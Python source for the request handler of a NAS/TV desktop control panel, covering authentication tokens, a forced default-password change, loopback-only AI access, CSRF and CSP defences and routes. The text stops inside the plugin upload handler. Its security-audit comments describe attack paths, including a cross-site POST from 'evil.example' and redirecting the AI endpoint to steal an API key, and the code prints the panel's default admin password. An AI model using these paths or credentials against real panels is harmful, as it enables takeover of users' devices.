# coding: utf-8
"""panel_routes: panel.py 按职责拆出的部分。

函数的全局名一律经 _P（由 panel.py 注入的本实例模块）解析，
这样单元测试用 importlib 多次加载 panel.py 时，各实例互不串台；
测试对 panel.<name> 的 monkeypatch 也仍然生效。
"""

__all__ = ['_ai_quota_load', '_ai_quota_save', 'ai_quota_take', 'Handler', '_native_path_allowed', 'native_cmd_ok', 'normalize_tv_app_entries', '_carry_voice', '_tv_apps_write', '_tv_conf_load', '_layout_key', '_layout_catalog', '_layout_home', '_layout_state', '_layout_auto_pos', '_layout_reset', '_layout_move', 'builtin_plugins_dir', 'ensure_builtin_plugins', 'plugin_sandbox_status', '_plugins_state', '_drop_plugin_from_conf', 'app_start_pkg', '_plugin_cli', '_report_dead_entries', 'sync_new_apps_into_conf', '_sync_new_apps_into_conf_unlocked', '_self_signed_cert', '_panel_tls_context', '_PanelHTTPServer', '_UnixHTTPServer', 'cmd_serve', 'LOCAL_API_PREFIX', 'LOCAL_APP_PREFIX', 'LOCAL_VOICE_PREFIX', 'SECRET_PATHS', 'SECRET_POST_PATHS', 'APP_PKG_RE', 'MUST_CHANGE_PATHS']

def _ai_quota_load():
    try:
        with open(_P.AI_QUOTA_PATH, "r", encoding="utf-8") as fh:
            d = _P.json.load(fh)
        if isinstance(d, dict):
            _P._AI_DAY["day"] = str(d.get("day") or "")
            _P._AI_DAY["n"] = int(d.get("n") or 0)
    except (OSError, ValueError, TypeError):
        pass


def _ai_quota_save():
    try:
        _P.os.makedirs(_P.PKGVAR, exist_ok=True)
        tmp = _P.AI_QUOTA_PATH + ".tmp"
        with open(tmp, "w", encoding="utf-8") as fh:
            _P.json.dump(_P._AI_DAY, fh)
        _P.os.replace(tmp, _P.AI_QUOTA_PATH)
    except OSError:
        pass


def ai_quota_take():
    """记一次调用。返回 (ok, reason)。"""
    now = _P.time.time()
    day = _P.time.strftime("%Y-%m-%d", _P.time.localtime(now))
    with _P._AI_LOCK:
        _P._ai_quota_load()
        if _P._AI_DAY.get("day") != day:
            _P._AI_DAY["day"] = day
            _P._AI_DAY["n"] = 0
        _P._AI_HITS[:] = [t for t in _P._AI_HITS if now - t < 60]
        if len(_P._AI_HITS) >= _P.AI_MIN_LIMIT:
            return False, "问得太快了：每分钟最多 %d 次，稍等一下" % _P.AI_MIN_LIMIT
        if _P._AI_DAY["n"] >= _P.AI_DAY_LIMIT:
            return False, "今天的 AI 调用到了上限（%d 次）" % _P.AI_DAY_LIMIT
        _P._AI_HITS.append(now)
        _P._AI_DAY["n"] += 1
        _P._ai_quota_save()
        return True, ""


class Handler(_P.BaseHTTPRequestHandler):
    server_version = "fnos-desktop/dev"
    # 单个连接的读写超时：没有它，慢速连接可以永久占着 ThreadingHTTPServer 的线程。
    timeout = 30
    MAX_BODY = 64 * 1024

    def log_message(self, fmt, *args):
        pass

    # ---- 认证 ----
    # 审计 #8：Cookie 不再存密码本身。登录成功后签发随机 token
    # （secrets.token_urlsafe，进程内存保存），_auth_ok 只比对 token。
    # 密码泄露面收窄到「登录那一次 POST 请求体」，Cookie 即使被读走
    # 也换不到密码、改密码后旧 token 自动失效（TOKENS 以密码为域）。
    TOKEN_COOKIE = "fdpwd"

    def _password(self):
        # 兜底默认口令：老配置里 panel_pwd 为空（升级前是「局域网免密」）时，
        # 不能退回空密码分支，而是按默认口令要求登录、再强制改密。
        return _P.read_conf().get("panel_pwd") or _P.DEFAULT_PANEL_PWD

    def _panel_user(self):
        return str(_P.read_conf().get("panel_user") or _P.DEFAULT_PANEL_USER).strip() \
            or _P.DEFAULT_PANEL_USER

    def _must_change_pwd(self):
        """是否处于「必须改密」状态（默认口令未换，或配置显式标了）。

        空口令也算：老版本「留空 = 局域网免密」的配置升级上来后，实际生效的
        是默认口令（见 _password），所以同样必须先改。
        """
        conf = _P.read_conf()
        if _P.norm_bool(conf.get("panel_must_change"), "0") == "1":
            return True
        return (conf.get("panel_pwd") or "") in ("", _P.DEFAULT_PANEL_PWD)

    def _strip_prefix(self, path):
        """剥掉飞牛统一网关留下的 /app/<app> 前缀。

        trim_http_cgi 的 proxy_pass 不裁路径，网关把 /app/fnos-desktop/api/x
        原样送到 18620；本进程路由是按 "/api/x" 精确匹配的，不剥就全落空。
        局域网直连没有前缀，_pfx 为空，行为和以前完全一致。
        """
        pfx = _P._path_prefix()
        self._pfx = ""
        if pfx and (path == pfx or path.startswith(pfx + "/")):
            self._pfx = pfx
            rest = path[len(pfx):]
            return rest or "/"
        return path

    def _cookie(self):
        for part in (self.headers.get("Cookie") or "").split(";"):
            key, _, val = part.strip().partition("=")
            if key == self.TOKEN_COOKIE:
                return val
        return ""

    def _auth_hint(self):
        """401 的提示语：说清是「要登录」还是「要先改默认密码」。"""
        if self._must_change_pwd():
            return "请先登录并修改安装时的默认密码（默认账号 admin / 密码 123456789）"
        return "需要面板密码"

    def _peer_local(self):
        """请求来源是不是「真·本机这一跳」。

        审计 2026-12-09（F-02）：面板默认空密码（局域网免密是用户拍板的
        产品语义），但它又监听 0.0.0.0，还挂在统一网关后面。空密码 + 公网
        可达 = 任何人都是面板管理员，而面板能存原生应用命令。这里不改变
        「局域网免密」这件事本身，只把「公网」从这条语义里摘出去。
        unix socket 是统一网关：它确实在 NAS 后面，但那个 socket 是 0666，
        本机任何用户（包括低权限的普通账号）都能直连，前面并没有"已登录"
        这件事可依赖，而面板进程是 root。所以空密码时 unix/匿名对端不算
        本机，必须先在面板里设密码。

        审计 FNTV-01/FNTV-05（2026-12-10）：这里只回答「会不会是这台机器
        自己」，所以只认回环和网关那一跳；局域网来源交给 _peer_lan 判断，
        两者都不再含 link-local（169.254/16 只在没有 DHCP 的直连场景出现，
        不该被当成管理员，更不能当成云主机的元数据地址）。
        """
        host = self._peer_host()
        if host is None:
            return False
        if host == "loopback":
            return True
        return host == "gateway"

    def _peer_lan(self):
        """局域网私网来源（空密码时按产品语义仍然可用）。

        只认 RFC1918 / CGNAT 这类私网地址与回环；公网、link-local、以及
        分不清来源的匿名对端一律不算内网。
        """
        host = self._peer_host()
        if host is None:
            return False
        if host in ("loopback", "gateway"):
            return True
        try:
            ip = _P.ipaddress.ip_address(host)
        except ValueError:
            return False
        if ip.version == 6 and (ip.ipv4_mapped is not None):
            ip = ip.ipv4_mapped
        # ipaddress 的 is_private 把 169.254.0.0/16 也算进去了，而 link-local
        # 恰恰是"没配 DHCP 的直连"和云主机元数据服务的地址段（FNTV-05），
        # 必须单独排除，不能只看 is_private。
        if ip.is_link_local or ip.is_reserved or ip.is_unspecified:
            return False
        return bool(ip.is_private or ip.is_loopback)

    def _peer_host(self):
        """把 client_address 归一成 loopback / gateway / <ip> / None。"""
        try:
            peer = str((self.client_address or ("",))[0])
        except (IndexError, TypeError):
            return None
        if peer.startswith("unix:"):
            # 统一网关（trim_http_cgi，以 root 跑）经 app.sock 转发进来。socket
            # 已经是 0600 root-only（见 cmd_serve），能连上来的只有网关；而网关
            # 对 /app/fnos-desktop 是 is_admin_only，能走到这一步说明已经过了
            # fnOS 的管理员登录。
            try:
                uid = int(peer.split(":")[1])
            except (IndexError, ValueError):
                return None
            return "gateway" if uid == 0 else None
        if peer in ("unix", "", "localhost"):
            return None
        if peer in ("127.0.0.1", "::1", "::ffff:127.0.0.1"):
            return "loopback"
        return peer

    def _auth_ok(self, query=None):
        # 2026-12-11：面板恒有密码（默认口令也要先登录），所以不再有
        # 「空密码 → 内网免密放行」的分支。凡是没带有效 Cookie 的请求，
        # 不管来自内网、公网还是网关，一律 401。
        want = self._password()
        # 审计 2026-11-24：只认 Cookie，不再接受 ?p=<token>。
        # 旧入口会让 token 出现在 URL/历史/Referer 里；panel 页面固定 "/"，
        # 没有任何必须走 query 的链路。
        got = self._cookie()
        if not got:
            return False
        entry = _P.TOKENS.get(want)
        if not entry:
            return False
        tok, issued = entry
        if _P.time.time() - float(issued) > _P.TOKEN_TTL:
            _P.TOKENS.pop(want, None)
            return False
        return _P._const_eq(got, tok)

    def _route_gate(self, method, path):
        """接口权限表的第一道闸（架构第 6 项）。

        只对 /api/ 与页面入口生效，静态资源照旧走后面的分支。判定：
          * 没登记 → 404（新增接口必须先在 fntv_contracts/api.py 登记）
          * public → 放行；其余类别交给后面的既有判定（登录/口令/管理员）
        这样「这个接口要什么权限」在表里一眼能看出来，不再散在 2500 行 if 里。
        """
        if not (path == "/" or path in ("/login", "/set-password")
                or path.startswith("/api/")):
            return True                      # 静态资源，不进权限表
        cls = _P.C_API.route_class(method, path)
        if cls is None:
            self._json({"ok": False, "error": "接口不存在"}, 404)
            return False
        return True

    # 本机回环直连放行 /api/ai/*：电视上说话问 AI 这条链路，AI 配置（接口
    # 地址、密钥）在面板进程（root）手里，TV 启动器跑在 mohui945 拿不到，
    # 也不该为了它给用户会话写专条 sudoers 提权。最省事的做法是让启动器
    # 直接问面板，由面板出去请求外部接口。
    #
    # 放行条件三条同时成立：对端是回环、Host 是回环、且没有任何
    # X-Forwarded-*。经反向代理/FN Connect 进来的请求一定带 X-Forwarded-*，
    # 不会因为「代理把 Host 改写成 127.0.0.1」而被误放行。
    def _local_api_ok(self, path):
        path = str(path or "")
        # 审计 2026-12-09（F-04）：改 /api/ai/config 是「写」——把 Base URL
        # 改成攻击者主机，下一次 chat 面板就会把已保存的 Bearer Key 带过去。
        # 这条必须管理员认证；电视端只读 status / 只发 chat，不需要它。
        if path.rstrip("/") == "/api/ai/config":
            return False
        # 同理：改回答语音的音色也得管理员认证，不然内网谁都能把电视声音换掉
        if path.rstrip("/") == "/api/tts/config":
            return False
        # 「哪些接口能用本机口令」不在代码里按前缀猜，由契约包的权限表声明：
        # 只有 session_or_local / local 这两类才走本机通道，没登记的一律不放行。
        method = getattr(self, "command", "GET")
        if not _P.C_API.local_allowed(method, path):
            return False
        for h in ("X-Forwarded-For", "X-Forwarded-Host",
                  "X-Forwarded-Uri", "X-Real-IP"):
            if self.headers.get(h):
                return False
        # 判定收在 local_auth.trusted_local() 一处（对端回环 + Host 回环 +
        # 无转发头 + 口令正确），别的服务调同一个函数。
        #
        # 2.7.83 起这里不再有任何「出错就放行」：local_auth 导入失败直接
        # 拒绝（面板启动时也会因此拒绝启动，见 serve 开头），口令刚生成也
        # 不放行（安装/升级脚本在启面板之前先跑 local_auth.py 生成口令）。
        if _P.local_auth is None:
            return False
        return _P.local_auth.trusted_local(self)

    def _secret_ok(self):
        """能不能碰「密钥 / root 动作」这一类接口（FNTV-01 2026-12-10）。

        2026-12-11 起面板恒有密码，「留空 = 局域网免密」那条语义没有了，
        所以这里等价于「已登录」。保留这个函数是为了把判定收在一处：
        以后若引入只读/低权限视图，改这里就够了。
        """
        return self._auth_ok()

    def _issue_token(self):
        """为当前密码签发（或复用）会话 token；密码改变则旧 token 失效。"""
        want = self._password()
        entry = _P.TOKENS.get(want)
        now = _P.time.time()
        if entry and now - float(entry[1]) <= _P.TOKEN_TTL:
            return entry[0]
        tok = _P.secrets.token_urlsafe(32)
        _P.TOKENS[want] = (tok, now)
        return tok

    def _send(self, code, body, ctype="application/json; charset=utf-8"):
        if isinstance(body, str):
            # 走飞牛统一网关（FN Connect）时面板挂在 /app/<app> 子路径下，
            # 页面里的 fetch('/api/...') 是绝对路径，会被浏览器打到站根。
            # 这里把前缀注入到页面最前面，劫持 fetch/XHR 补前缀。
            if "text/html" in ctype:
                # 前缀为空（局域网直连）时也要注入：页面里的 location.href 跳转
                # 统一走 _ftvP()，那个函数由这段脚本提供，不注入就会 ReferenceError。
                body = _P._inject_prefix(body, getattr(self, "_pfx", "") or "")
            body = body.encode("utf-8")
        try:
            self.send_response(code)
            self.send_header("Content-Type", ctype)
            self.send_header("Content-Length", str(len(body)))
            self.send_header("Cache-Control", "no-store")
            self.send_header("Referrer-Policy", "no-referrer")
            self.send_header("X-Content-Type-Options", "nosniff")
            # 审计 v2 F-19D：面板没有浏览器侧的第二道防线——任何 HTML 页面
            # （包括被网关代理出来的第三方页）都能把它嵌进 iframe 做点击劫持，
            # 页面里的 <base>/插件也完全不受限。这里只加「不改变现有页面行为」
            # 的那几条：禁 base 改写、禁插件、表单限同源。script-src 不动，
            # 面板本身就靠内联脚本，收紧会直接打不开。
            #
            # frame-ancestors 不再放开到「任意 http/https 源」（架构第 6 项）：
            # 那样等于任何站点都能把面板嵌进自己的页面做点击劫持。现在按请求
            # 的 Host 算出白名单：'self' + 同一台机器上的飞牛桌面/网关端口
            # （5666 桌面、5667 HTTPS、18620 自己）。别的源要嵌必须显式写
            # FNTV_FRAME_ANCESTORS（空格分隔），不再有隐式全开。
            self.send_header(
                "Content-Security-Policy",
                "frame-ancestors %s; base-uri 'none'; "
                "object-src 'none'; form-action 'self'"
                % _P._frame_ancestors(self.headers.get("Host") or ""))
            self.end_headers()
            self.wfile.write(body)
        except (BrokenPipeError, ConnectionResetError):
            # 2 秒轮询 + 用户随手关页面：响应写到一半对端消失是常态，
            # 不能让它冒泡到 socketserver 把整段 traceback 刷进 panel.log。
            return

    def _redirect(self, location):
        pfx = getattr(self, "_pfx", "")
        if pfx and location.startswith("/") \
                and location != pfx and not location.startswith(pfx + "/"):
            location = pfx + location
        self.send_response(302)
        self.send_header("Location", location)
        self.send_header("Content-Length", "0")
        self.end_headers()

    def _json(self, obj, code=200):
        self._send(code, _P.json.dumps(obj, ensure_ascii=False))

    def _body(self):
        try:
            n = int(self.headers.get("Content-Length") or 0)
            if n < 0 or n > self.MAX_BODY:
                return {}
            raw = self.rfile.read(n) if n else b"{}"
            data = _P.json.loads(raw.decode("utf-8"))
            return data if isinstance(data, dict) else {}
        except (ValueError, OSError):
            return {}

    def _raw_body(self, limit):
        """读原始字节，不解析。语音是 WAV，_body() 按 JSON 解会直接返回 {}。"""
        try:
            n = int(self.headers.get("Content-Length") or 0)
            if n <= 0 or n > limit:
                return None
            return self.rfile.read(n)
        except (ValueError, OSError):
            return None

    def _form_body(self):
        """解析 application/x-www-form-urlencoded 请求体（登录表单用）。"""
        try:
            n = int(self.headers.get("Content-Length") or 0)
            if n < 0 or n > self.MAX_BODY:
                return {}
            raw = self.rfile.read(n) if n else b""
            data = _P.parse_qs(raw.decode("utf-8"), keep_blank_values=True)
            return {k: v[0] for k, v in data.items() if v}
        except (ValueError, OSError):
            return {}

    # ---- 路由 ----
    def do_GET(self):
        if _P.os.environ.get("FNOS_TV_REQ_LOG") == "1":
            # 诊断用：确认经 FN Connect / 手机 App 打开时到底带了什么 Host 和路径。
            # cookie 只记名字不记值，够判断网关用哪个会话 cookie 就行。
            cks = ",".join(sorted({
                c.split("=", 1)[0].strip()
                for c in (self.headers.get("Cookie") or "").split(";")
                if "=" in c})) or "-"
            _P.log("REQ %s host=%s xfh=%s xfp=%s ck=%s ref=%s ua=%s" % (
                self.path, self.headers.get("Host"),
                self.headers.get("X-Forwarded-Host"),
                self.headers.get("X-Forwarded-Prefix") or self.headers.get("X-Forwarded-Uri"),
                cks,
                (self.headers.get("Referer") or "")[:80],
                (self.headers.get("User-Agent") or "")[:60]))
        parsed = _P.urlparse(self.path)
        path = parsed.path.rstrip("/") or "/"
        path = self._strip_prefix(path)
        query = _P.parse_qs(parsed.query)
        # 权限表在这里过第一道：/api/ 下的路径没登记就是 404，不再落到下面的
        # if/elif 链里碰运气（架构第 6 项：宁可 404，也不「默认放行」）。
        if not self._route_gate("GET", path):
            return

        if path == "/login":
            # 审计 #9：登录页本身只渲染表单；校验移到 do_POST（密码不再进
            # URL/历史/Referer）。GET /login?p=... 的旧入口不再承认密码。
            # 2026-12-11：面板恒有密码，不再有「没设密码就直接放行」的分支；
            # 已登录的人再打开登录页，按是否需改密分流。
            if self._auth_ok(query):
                self._redirect("/set-password" if self._must_change_pwd() else "/")
                return
            self._send(200, _P._login_html(pfx=self._pfx, user=self._panel_user()),
                       "text/html; charset=utf-8")
            return

        if path == "/set-password":
            # 强制改密页。没登录就先给登录页（页面本身不含任何业务数据）。
            if not self._auth_ok(query):
                self._send(200, _P._login_html(pfx=self._pfx, user=self._panel_user()),
                           "text/html; charset=utf-8")
                return
            self._send(200, _P._force_pwd_html(self._pfx), "text/html; charset=utf-8")
            return

        if not self._auth_ok(query) and not self._local_api_ok(path):
            if path == "/":
                self._send(200, _P._login_html(pfx=self._pfx, user=self._panel_user()),
                           "text/html; charset=utf-8")
                return
            self._json({"ok": False, "auth_required": True,
                        "error": self._auth_hint()}, 401)
            return

        # 「默认口令还没换」：除改密页/改密接口外一律关门。首页给强制改密页，
        # 其余接口回 403 + must_change_password，前端据此跳过去。
        # 本机回环那一小撮接口（电视语音问 AI / 起上游应用 / 登记语音能力）
        # 不挡：电视上没有键盘，挡了它们等于首装未改密时电视功能全废。
        if (self._must_change_pwd() and path not in _P.MUST_CHANGE_PATHS
                and not self._local_api_ok(path)):
            if path == "/":
                self._send(200, _P._force_pwd_html(self._pfx),
                           "text/html; charset=utf-8")
            else:
                self._json({"ok": False, "auth_required": True,
                            "must_change_password": True,
                            "error": "首次使用必须先修改默认密码"}, 403)
            return

        if path in _P.SECRET_PATHS and not self._secret_ok():
            self._json({"ok": False, "auth_required": True, "secret": True,
                        "error": "空密码时「改密钥 / 改上游 / 装包起应用」"
                                 "只允许在 NAS 本机操作，请先设置面板访问密码"},
                       403)
            return

        if path == "/":
            self._send(200, _P.PAGE, "text/html; charset=utf-8")
            return

        if path == "/api/remote/ping":
            st = _P.remote_agent_cmd({"t": "state"})
            st["pair_left"] = _P.remote_pair_left()
            self._json(st)
            return

        if path == "/api/display":
            self._json(_P.display_state())
            return

        if path == "/api/status":
            self._json(_P.collect_status())
            return

        if path == "/api/config":
            conf = _P.redact_conf(_P.read_conf())
            conf["screen_idle_sec"] = str(_P.read_screen_idle())
            # 密码一律不回传给页面：面板 HTML 里只要带了明文密码，任何一个
            # 能读到页面的人（或一次误截图）就等于拿到了 NAS 凭据。
            # 页面需要知道的只是「存没存」——够用来显示状态了。
            self._json(conf)
            return

        if path == "/api/installed-apps":
            self._json({"ok": True, "apps": _P.discover_installed_apps()})
            return

        if path == "/api/live-source":
            data = _P.read_live_source()
            self._json({"ok": True, "m3u": data.get("m3u", ""),
                        "channels": data.get("channels", 0),
                        "updated": data.get("updated", "")})
            return

        if path == "/api/ai/status":
            if _P.ai_bridge is None:
                self._json({"ok": False, "available": False,
                            "error": "AI 模块未加载：%s" % _P.AI_IMPORT_ERROR})
                return
            st = _P.ai_bridge.status()
            st["ok"] = bool(st.get("available"))
            self._json(st)
            return

        if path == "/api/tts/status":
            self._json(_P.tts_status_payload())
            return

        if path == "/api/voice":
            data = _P.read_voice_config()
            out = _P.voice_public_config(data)
            out["ok"] = True
            self._json(out)
            return

        if path == "/api/voice-models":
            self._json(_P.voice_models_payload())
            return

        if path == "/api/voice-models/progress":
            # 下载时页面 1 秒轮询一次这个接口，只回内存里的任务状态，不扫盘。
            self._json({"ok": True, "job": _P._voice_job_pub()})
            return

        if path == "/api/mediatv":
            self._json(_P.media_tv_state())
            return

        if path == "/api/tv-apps":
            # GET 必须只读：早先这里顺带调 sync_new_apps_into_conf() 改
            # tv_apps.json，于是任意网页一个 <img src=".../api/tv-apps"> 就能
            # 触发一次配置写入（GET 没有 Origin/Content-Type 可卡，拦不住）。
            # 同步改由启动时 + 后台 60 秒循环 + POST 保存时负责，最坏延迟 60 秒。
            # BUG-3 修复：读与补图标持锁拿一致快照；补图标只改内存里的响应数据，
            # 持久化统一由 sync 循环负责（GET 绝不写盘）。
            with _P._TV_APPS_LOCK:
                try:
                    with open(_P.TV_APPS_CONF, encoding="utf-8") as fh:
                        data = _P.json.load(fh)
                except (OSError, ValueError):
                    data = {"apps": []}
                # 缺图标的条目在这里补齐（应用中心里装的第三方应用）
                fixed_icons = 0
                try:
                    fixed_icons = _P.backfill_app_icons(data.get("apps") or [])
                except Exception:
                    fixed_icons = 0
            apps = []
            _seen_url = set()
            for a in (data.get("apps") or []):
                if not isinstance(a, dict):
                    continue
                key = _P.tv_app_key(a)
                if not key or key in _seen_url:
                    continue
                _seen_url.add(key)
                # 不可用的记录照样返回（打 available=false）：面板要能让用户看见
                # 并删掉它。以前这里直接过滤，用户卸了应用，记录在面板里消失了
                # 却还留在文件里，成了既看不见也删不掉的幽灵条目。
                item = dict(a)
                item["available"] = bool(_P.tv_entry_available(a))
                apps.append(item)
            names = {a.get("name") for a in apps}
            # 首页就是用户自己排的那几个，**不按清单顺序补齐**（第 7 项：固定 5 格，
            # 空着的格子由桌面画占位；面板前端自己补空选项）。
            home = [n for n in (data.get("home") or [])
                    if isinstance(n, str) and n in names]
            # BUG-3 修复：GET 不再写盘。fixed_icons>0 只说明响应里补了图标，
            # 落盘由 sync 循环（持同一把锁）完成，最坏延迟 60 秒。
            warn = {"needs_nas_login": False, "apps": []}
            try:
                conf_now = _P.read_conf()
                have_cred = bool(str(conf_now.get("nas_user") or "").strip()
                                 and conf_now.get("nas_pass"))
                if not have_cred:
                    gw = _P.gateway_thirdparty_names()
                    hit = [a.get("name") for a in apps
                           if a.get("name") in gw]
                    if hit:
                        warn = {"needs_nas_login": True, "apps": hit}
            except Exception:
                pass
            self._json({"ok": True, "apps": apps, "home": home,
                        "warning": warn, "conf_path": _P.TV_APPS_CONF})
            return

        if path == "/api/tv-plugins":
            self._json(_P._plugins_state())
            return

        if path == "/api/tv-layout":
            # 算不出来也必须回 JSON：前端拿不到 JSON 就永远停在「读取中…」
            # （catch 里以前是空的，真机上就是一直转圈、看不到任何原因）。
            try:
                self._json(_P._layout_state())
            except Exception as exc:                 # noqa: BLE001
                _P.log("布局读取失败：%r" % (exc,))
                self._json({"ok": False, "items": [], "holes": [],
                            "error": "布局读取失败：%s" % (exc,)})
            return

        if path == "/api/entry-diag":
            # 只读诊断：这条应用在两个库里的真实入口 + 最近几条入口日志。
            # 点开只有「拒绝连接 / invalid token」时，先看这里，别猜。
            logs = []
            try:
                with open(_P.LOG_PATH, encoding="utf-8", errors="replace") as fh:
                    logs = [ln.rstrip() for ln in fh if "入口" in ln][-8:]
            except OSError:
                pass
            self._json({"ok": True, "rows": _P._entry_rows(), "log": logs})
            return

        if path == "/api/login-diag":
            self._json({"ok": True, "diag": _P.login_diagnostics(_P.read_conf().get("user", ""))})
            return

        if path == "/api/hw-drivers":
            if _P.hw_driver is None:
                self._json({"ok": False, "available": False,
                            "error": "驱动检测模块未加载（%s）"
                                     % (_P.HW_IMPORT_ERROR or "未知原因")})
                return
            force = (query.get("force", ["0"])[0] == "1")
            try:
                data = _P.hw_driver.detect(force=force)
            except Exception as exc:             # noqa: BLE001
                self._json({"ok": False, "available": True,
                            "error": "检测失败：%r" % (exc,)})
                return
            self._json({"ok": True, "available": True, "hw": data,
                        "action": _P.get_hw_state()})
            return

        self._json({"ok": False, "error": "not found"}, 404)

    def do_POST(self):
        parsed = _P.urlparse(self.path)
        path = parsed.path.rstrip("/") or "/"
        path = self._strip_prefix(path)
        # 与 do_GET 同一道闸：没登记的接口直接 404（不回落到后面的判断链）
        if not self._route_gate("POST", path):
            return

        query = _P.parse_qs(parsed.query)

        # 审计补漏：CSRF。原先 POST 只要 body 是 JSON 就执行，既不查 Origin 也不
        # 看 Content-Type，于是任意网页用 text/plain 的「简单请求」就能驱动面板
        # （实测 Origin: http://evil.example → 200 + 动作入队）。两道闸：
        #   1) 带 Origin 且与 Host 不一致 → 403；
        #   2) POST /api/* 必须 application/json —— 跨站带这个头要预检，而这里不
        #      实现 CORS 预检，浏览器会自己把它们拦在外面。
        # /login 是表单（x-www-form-urlencoded），所以 Content-Type 只卡 /api/*。
        if _P._cross_site(self.headers.get("Origin"), self.headers.get("Host"),
                       self.headers.get("X-Forwarded-Host"),
                       self.client_address[0] if self.client_address else "",
                       self.headers.get("Sec-Fetch-Site"),
                       allow_opaque_origin=(path == "/login")):
            _P.log("拒绝跨站 POST %s：Origin=%r Host=%r XFH=%r Sec-Fetch-Site=%r remote=%r UA=%r" % (
                self.path, self.headers.get("Origin"), self.headers.get("Host"),
                self.headers.get("X-Forwarded-Host"),
                self.headers.get("Sec-Fetch-Site"),
                self.client_address[0] if self.client_address else "",
                (self.headers.get("User-Agent") or "")[:80]))
            self._json({"ok": False,
                        "error": "拒绝跨站请求：Origin 与 Host 不一致"}, 403)
            return
        if path.startswith("/api/"):
            ctype = (self.headers.get("Content-Type") or "")
            ctype = ctype.split(";")[0].strip().lower()
            # 语音是唯一收二进制的接口（WAV），别的 /api/* 一律 JSON。
            # 这道守卫是防 CSRF 的：audio/wav 不能用来发跨站表单，放行没风险。
            allow = {"application/json"}
            if path == "/api/remote/voice":
                allow.add("audio/wav")
                allow.add("application/octet-stream")
            # 插件包：application/zip 同样属于「浏览器不会让跨站表单发出」的类型，
            # 放行它不会打开 CSRF 口子（见上面那段审计注释）。
            if path == "/api/tv-plugins/upload":
                allow.add("application/zip")
                allow.add("application/octet-stream")
                allow.add("application/x-zip-compressed")
            if ctype not in allow:
                self._json({"ok": False, "error":
                            "POST /api/* 必须使用 Content-Type: application/json"
                            "（当前为 %r）" % (ctype or "空")}, 415)
                return

        # 审计 #9：登录走 POST 表单，密码只在请求体里，不进 URL。
        if path == "/login":
            ip = self.client_address[0]
            if _P._login_locked(ip):
                self._json({"ok": False,
                            "error": "密码错误次数过多，请 1 分钟后再试"}, 429)
                return
            form = self._form_body()
            supplied = form.get("p", "")
            supplied_u = (form.get("u") or "").strip() or _P.DEFAULT_PANEL_USER
            want = self._password()
            # 账号 + 密码都对才发 token。账号只是登录标识（不做权限分级），
            # 但仍然要校验——否则登录页上的「账号」就是摆设。
            if (supplied and _P._const_eq(supplied, want)
                    and _P._const_eq(supplied_u, self._panel_user())):
                _P._login_note(ip, True)
                tok = self._issue_token()
                # 默认口令没换：直接送到强制改密页，不进主界面。
                target = "/set-password" if self._must_change_pwd() else "/"
                self.send_response(302)
                self.send_header("Set-Cookie",
                                 "%s=%s; Path=/; HttpOnly; SameSite=Strict; Max-Age=%d"
                                 % (self.TOKEN_COOKIE, tok, _P.TOKEN_TTL))
                self.send_header("Location", (self._pfx or "") + target)
                self.send_header("Content-Length", "0")
                self.end_headers()
                return
            _P._login_note(ip, False)
            self._send(200, _P._login_html("账号或密码不正确，请重新输入",
                                        pfx=self._pfx, user=self._panel_user()),
                       "text/html; charset=utf-8")
            return

        if not self._auth_ok(query) and not self._local_api_ok(path):
            self._json({"ok": False, "auth_required": True,
                        "error": self._auth_hint()}, 401)
            return

        # 改密接口：默认口令状态下唯一可写的接口，所以放在 must_change 闸前面。
        # 要求旧密码正确（防「拿着别人的会话把密码改走」），新密码过基本校验。
        if path == "/api/panel/change-password":
            data = self._body()
            old = str(data.get("old") or "")
            new = str(data.get("new") or "")
            if not _P._const_eq(old, self._password()):
                _P._login_note(self.client_address[0], False)
                self._json({"ok": False, "error": "当前密码不正确"}, 403)
                return
            if len(new) < _P.PWD_MIN_LEN:
                self._json({"ok": False,
                            "error": "新密码至少 %d 位" % _P.PWD_MIN_LEN}, 400)
                return
            if len(new) > 64:
                self._json({"ok": False, "error": "新密码最多 64 位"}, 400)
                return
            if _P.re.search(r"[\r\n]", new):
                self._json({"ok": False, "error": "新密码不能包含换行"}, 400)
                return
            if new == _P.DEFAULT_PANEL_PWD:
                self._json({"ok": False,
                            "error": "新密码不能还是默认密码"}, 400)
                return
            conf = _P.read_conf()
            conf["panel_pwd"] = new
            conf["panel_must_change"] = "0"
            _P.write_conf(conf)      # 写盘顺手清空全部旧 token
            tok = self._issue_token()
            _P.log("面板密码已修改（账号 %s，来源 %s）"
                % (self._panel_user(), self.client_address[0]))
            # 换发新 token：write_conf 清空了全部旧 token，不在这里补一张
            # Cookie，用户改完密码立刻跳首页就会被踢回登录页。
            body = _P.json.dumps({"ok": True}).encode("utf-8")
            self.send_response(200)
            self.send_header("Content-Type", "application/json; charset=utf-8")
            self.send_header("Set-Cookie",
                             "%s=%s; Path=/; HttpOnly; SameSite=Strict; Max-Age=%d"
                             % (self.TOKEN_COOKIE, tok, _P.TOKEN_TTL))
            self.send_header("Content-Length", str(len(body)))
            self.end_headers()
            self.wfile.write(body)
            return

        # 默认口令未换：除改密外一律关门（不可绕过）。本机回环的电视接口同样
        # 放行，理由见 GET 那一处。
        if (self._must_change_pwd() and path not in _P.MUST_CHANGE_PATHS
                and not self._local_api_ok(path)):
            self._json({"ok": False, "auth_required": True,
                        "must_change_password": True,
                        "error": "首次使用必须先修改默认密码"}, 403)
            return

        if (path in _P.SECRET_PATHS or path in _P.SECRET_POST_PATHS) \
                and not self._secret_ok():
            self._json({"ok": False, "auth_required": True, "secret": True,
                        "error": "空密码时「改密钥 / 改上游 / 装包起应用 / "
                                 "装插件」只允许在 NAS 本机操作，"
                                 "请先设置面板访问密码"},
                       403)
            return

        if path == "/api/remote/voice":
            # 放在 _body() 之前：语音是二进制，先按 JSON 读会把请求体吞掉
            raw = self._raw_body(_P.MAX_VOICE_BODY)
            if raw is None:
                self._json({"ok": False, "error": "bad_voice_body"}, 400)
                return
            if len(raw) < 45 or raw[:4] != b"RIFF" or raw[8:12] != b"WAVE":
                self._json({"ok": False, "error": "not_wav"}, 400)
                return
            self._json(_P.remote_agent_voice(raw))
            return

        if path == "/api/tv-plugins/upload":
            # 同样必须放在 _body() 之前：插件包是 zip，先按 JSON 解会把
            # 请求体整个吞掉（现象就是「没收到文件」）。
            if _P.tv_plugin is None:
                self._json({"ok": False, "error": "插件模块未加载"}, 503)
                return
            sandbox = _P.plugin_sandbox_status()
            if not sandbox["ok"]:
                # 装完默认是启用状态，而宿主不会直跑，等于装了个永远不会出现的
                # 磁贴。直接拒绝，并把原因说清楚。
                self._json({"ok": False, "sandbox": False,
                            "error": "这台机器不支持插件隔离，插件无法安装：%s"
                                     % sandbox["reason"]}, 409)
                return
